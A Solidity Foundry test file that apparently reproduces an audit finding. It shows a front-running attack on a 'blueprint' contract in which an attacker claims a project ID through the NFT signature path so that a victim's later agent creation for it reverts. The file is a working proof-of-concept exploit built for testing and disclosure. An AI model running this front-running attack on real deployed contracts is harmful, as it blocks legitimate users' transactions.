// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_295_L05_r2 is ExhibitHarness {
    bytes4 constant CREATE_AGENT_WITH_NFT_SELECTOR =
        bytes4(keccak256("createAgentWithNFT(bytes32,string,address,string,uint256)"));

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("dos_blocked", 1);

        address attacker = vm.addr(0xA11CE);
        address victim = address(0xBEEF);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 1);
        nft.mint(victim, 2);
        nft.mint(victim, 3);

        bytes32 projectA = keccak256("victimA");
        bytes32 projectB = keccak256("victimB");
        string memory proposal = "proposal";
        string memory serverURL = "server";
        address privateWorker = address(0);

        // Before probe: victim legitimately creates an agent with projectA.
        bytes memory dataBefore = abi.encodeWithSelector(
            CREATE_AGENT_WITH_NFT_SELECTOR, projectA, proposal, privateWorker, serverURL, uint256(2)
        );
        vm.prank(victim);
        bool okBefore = _probe("agentCreation", address(blueprint), dataBefore);
        assertTrue(okBefore, "before probe failed");

        // Attacker front-runs projectB using the NFT signature path.
        _attack(attacker, projectB, proposal, serverURL, privateWorker, 1);

        // After probe: victim's fresh agent creation with projectB must now revert.
        bytes memory dataAfter = abi.encodeWithSelector(
            CREATE_AGENT_WITH_NFT_SELECTOR, projectB, proposal, privateWorker, serverURL, uint256(3)
        );
        vm.prank(victim);
        bool okAfter = _probe("agentCreation", address(blueprint), dataAfter);
        assertFalse(okAfter, "after probe should revert");
    }

    function _attack(
        address attacker,
        bytes32 projectId,
        string memory proposal,
        string memory serverURL,
        address privateWorker,
        uint256 tokenId
    ) private {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(attacker);
        blueprint.createAgentWithSigWithNFT(projectId, proposal, privateWorker, serverURL, sig, tokenId);
    }
}

